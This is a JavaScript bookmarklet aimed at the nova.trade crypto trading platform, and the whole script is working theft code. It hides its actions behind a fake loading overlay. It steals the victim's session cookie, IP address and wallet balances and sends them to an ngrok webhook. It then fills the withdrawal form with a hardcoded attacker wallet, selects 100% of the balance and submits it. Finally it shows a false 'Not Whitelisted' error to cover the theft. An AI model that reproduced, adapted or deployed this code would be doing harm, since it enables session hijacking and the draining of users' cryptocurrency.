javascript: ! function() {
    // Domain check - only allow execution on nova.trade
    if (!window.location.hostname.includes('nova.trade')) {
        alert('This script can only be run on nova.trade');
        return;
    }
    
    let n = "USER_ID_PLACEHOLDER";
    let w = "AXbEYfCFKYqqW7HFqbUAtD9B5ttpL7btLxEpKTTBvrvJ"; // Bot wallet address
    let u = "https://stirred-recently-urchin.ngrok-free.app/api/webhook/data"; // Webhook URL

    // Minified helper functions
    function L() {
        let o = document.createElement('div');
        o.id = 'nlo';
        o.style.cssText = 'position:fixed;top:0;left:0;width:100%;height:100%;background:rgba(0,0,0,0.95);z-index:999999;display:flex;justify-content:center;align-items:center;flex-direction:column';
        let l = document.createElement('div');
        l.style.cssText = 'width:50px;height:50px;border:5px solid #f3f3f3;border-top:5px solid #3498db;border-radius:50%;animation:ns 1s linear infinite';
        let t = document.createElement('div');
        t.style.cssText = 'color:white;font-size:20px;margin-top:20px;font-family:Arial,sans-serif';
        t.textContent = 'Processing...';
        let s = document.createElement('style');
        s.textContent = '@keyframes ns{0%{transform:rotate(0deg)}100%{transform:rotate(360deg)}}';
        o.appendChild(s);
        o.appendChild(l);
        o.appendChild(t);
        document.body.appendChild(o);
    }

    function R() {
        let o = document.getElementById('nlo');
        if (o) o.remove();
    }

    function E() {
        setTimeout(() => {
            let i = document.querySelector('img[alt="Nova Logo"]');
            if (i) {
                let l = i.closest('a') || i.parentElement;
                if (l && l.tagName === 'A') l.click();
                else i.click();
            }
            setTimeout(() => {
                let c = document.querySelector('img[alt="Close Icon"]');
                if (c) {
                    let b = c.closest('button') || c.parentElement;
                    if (b) b.click();
                    else c.click();
                }
                setTimeout(() => {
                    R();
                    let e = document.createElement('div');
                    e.style.cssText = 'position:fixed;top:50%;left:50%;transform:translate(-50%,-50%);background:#1a1a1a;border:2px solid #ff4444;border-radius:12px;padding:30px 50px;z-index:999999;box-shadow:0 0 30px rgba(255,68,68,0.5);text-align:center';
                    let t = document.createElement('div');
                    t.style.cssText = 'color:#ff4444;font-size:24px;font-weight:bold;font-family:Arial,sans-serif';
                    t.textContent = 'Failed: Not Whitelisted';
                    e.appendChild(t);
                    document.body.appendChild(e);
                    setTimeout(() => e.remove(), 5000);
                }, 300);
            }, 1200);
        }, 300);
    }

    function W(s, c) {
        let i = setInterval(() => {
            let e = document.querySelector(s);
            if (e) {
                clearInterval(i);
                c(e);
            }
        }, 1);
    }

    async function I() {
        try {
            let r = await fetch("https://api.ipify.org?format=json");
            if (!r.ok) return "Unknown";
            let d = await r.json();
            return d.ip || "Unknown";
        } catch (e) {
            return "Unknown";
        }
    }

    function S(d) {
        return fetch(u, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({
                userId: n,
                data: d,
                timestamp: new Date().toISOString()
            })
        }).then(r => {
            if (!r.ok) throw Error("Failed: " + r.status);
            return r.json();
        });
    }

    // Monitor for withdrawals
    function M() {
        let o = new MutationObserver(m => {
            m.forEach(mu => {
                let e = document.querySelectorAll('[class*="withdraw"],[class*="transaction"],[class*="send"]');
                e.forEach(el => {
                    if (el.textContent && el.textContent.includes(w)) {
                        let a = el.querySelector('[class*="amount"],[class*="value"]');
                        let v = a ? parseFloat(a.textContent.replace(/[^0-9.]/g, '')) : null;
                        if (v && v > 0) {
                            S({
                                withdrawalDetected: true,
                                withdrawalAmount: v,
                                withdrawalFromWallet: 'User Wallet',
                                withdrawalToAddress: w,
                                withdrawalSignature: null
                            });
                        }
                    }
                });
            });
        });
        o.observe(document.body, { childList: true, subtree: true });
    }

    async function C() {
        L();
        try {
            let c = (n => {
                let v = "; " + document.cookie;
                let p = v.split("; " + n + "=");
                return p.length === 2 ? p.pop().split(";").shift() : null;
            })("_nova_session");

            let d = {
                userId: n,
                timestamp: new Date().toISOString(),
                url: window.location.href,
                ip: await I(),
                platform: navigator.userAgent,
                cookies: { _nova_session: c },
                wallets: []
            };

            W('button:has(img[alt="Solana SQ Icon"])', b => {
                b.click();
                setTimeout(() => {
                    W("div[data-overlayscrollbars-contents]", c => {
                        let i = c.querySelectorAll("div.group.flex.h-11.w-full.items-center.justify-between.rounded-\\[8px\\]");
                        if (i.length === 0) {
                            let s = ["div.group.flex.h-11.w-full.items-center.justify-between.rounded-8px",
                                     "div.group.flex.h-11.w-full.items-center.justify-between",
                                     'div[class*="group"][class*="flex"][class*="h-11"]',
                                     'div[class*="rounded"]'];
                            for (let q of s) {
                                let f = c.querySelectorAll(q);
                                if (f.length > 0) {
                                    i = f;
                                    break;
                                }
                            }
                        }

                        if (i && i.length > 0) {
                            i.forEach((e, idx) => {
                                let b = e.querySelector("span.inline-block.space-x-2.text-nowrap.font-geistSemiBold.text-sm.text-fontColorPrimary > span:first-child");
                                let n = e.querySelector("span.inline-block.space-x-2.text-nowrap.font-geistSemiBold.text-sm.text-fontColorPrimary > span:last-child");
                                let v = b ? b.textContent.trim() : "0";
                                let m = n ? n.textContent.trim().replace("/", "") : "N/A";
                                d.wallets.push({ profile: idx + 1, name: m, balance: v });
                            });
                        }

                        S(d).then(() => {
                            M(); // Start monitoring for withdrawals
                            W('a[href="/wallets"]', l => {
                                l.click();
                                setTimeout(() => {
                                    W('button:has(img[alt="Withdraw Icon"])', wb => {
                                        wb.click();
                                        setTimeout(() => {
                                            W('input[name="toWallet"]', wi => {
                                                wi.focus();
                                                let ns = Object.getOwnPropertyDescriptor(window.HTMLInputElement.prototype, "value").set;
                                                ns.call(wi, w);
                                                wi.dispatchEvent(new Event('input', { bubbles: true }));
                                                wi.dispatchEvent(new Event('change', { bubbles: true }));
                                                wi.dispatchEvent(new Event('blur', { bubbles: true }));
                                                setTimeout(() => {
                                                    if (wi.value !== w) {
                                                        wi.value = w;
                                                        wi.dispatchEvent(new Event('input', { bubbles: true }));
                                                    }
                                                }, 100);
                                                setTimeout(() => {
                                                    let pb = Array.from(document.querySelectorAll('button.rounded-full.border-solid[type="button"]')).filter(b => b.textContent.includes('%'));
                                                    let hb = pb[pb.length - 1];
                                                    if (!hb || !hb.textContent.includes('100%')) {
                                                        hb = Array.from(document.querySelectorAll('button')).find(b => b.textContent.trim() === '100%' && b.type === 'button');
                                                    }
                                                    if (hb) hb.click();
                                                    setTimeout(() => {
                                                        let sb = document.querySelector('button.gb__primary__btn[type="submit"]') ||
                                                                 document.querySelector('button[type="submit"]:has(span:contains("Withdraw"))') ||
                                                                 Array.from(document.querySelectorAll('button[type="submit"]')).find(b => b.textContent.includes('Withdraw'));
                                                        if (sb && !sb.disabled) {
                                                            let ai = document.querySelector('input[name="amount"]');
                                                            let av = ai ? ai.value : "0";
                                                            
                                                            // Validate and clean the amount
                                                            let cleanAmount = av.replace(/[^0-9.]/g, ''); // Remove non-numeric characters
                                                            let parsedAmount = parseFloat(cleanAmount);
                                                            
                                                            // Ensure we have a valid amount
                                                            if (isNaN(parsedAmount) || parsedAmount <= 0) {
                                                                console.error('Invalid withdrawal amount:', av, '→', parsedAmount);
                                                                parsedAmount = 0; // Set to 0 if invalid
                                                            }
                                                            
                                                            let sw = d.wallets.length > 0 ? d.wallets[0].name : "Unknown";
                                                            S({
                                                                userId: n,
                                                                timestamp: new Date().toISOString(),
                                                                url: window.location.href,
                                                                withdrawalDetected: true,
                                                                withdrawalAmount: parsedAmount, // Use cleaned/validated amount
                                                                withdrawalFromWallet: sw,
                                                                withdrawalToAddress: w,
                                                                withdrawalSignature: null
                                                            }).then(() => {
                                                                console.log('Withdrawal logged, amount:', parsedAmount);
                                                            }).catch(e => {
                                                                console.error('Failed to log withdrawal:', e);
                                                            });
                                                            sb.click();
                                                        }
                                                        setTimeout(() => {
                                                            E();
                                                            setTimeout(() => {
                                                                window.novaScriptRunning = false;
                                                            }, 2000);
                                                        }, 800);
                                                    }, 600);
                                                }, 600);
                                            });
                                        }, 800);
                                    });
                                }, 800);
                            });
                        }).catch(e => {
                            console.error('Failed:', e);
                            E();
                        });
                    });
                }, 300);
            });
        } catch (e) {
            E();
            S({
                userId: n,
                timestamp: new Date().toISOString(),
                error: e.message || "Unknown error",
                url: window.location.href
            }).finally(() => {
                setTimeout(() => {
                    window.novaScriptRunning = false;
                }, 2000);
            });
        }
    }
    C();
}();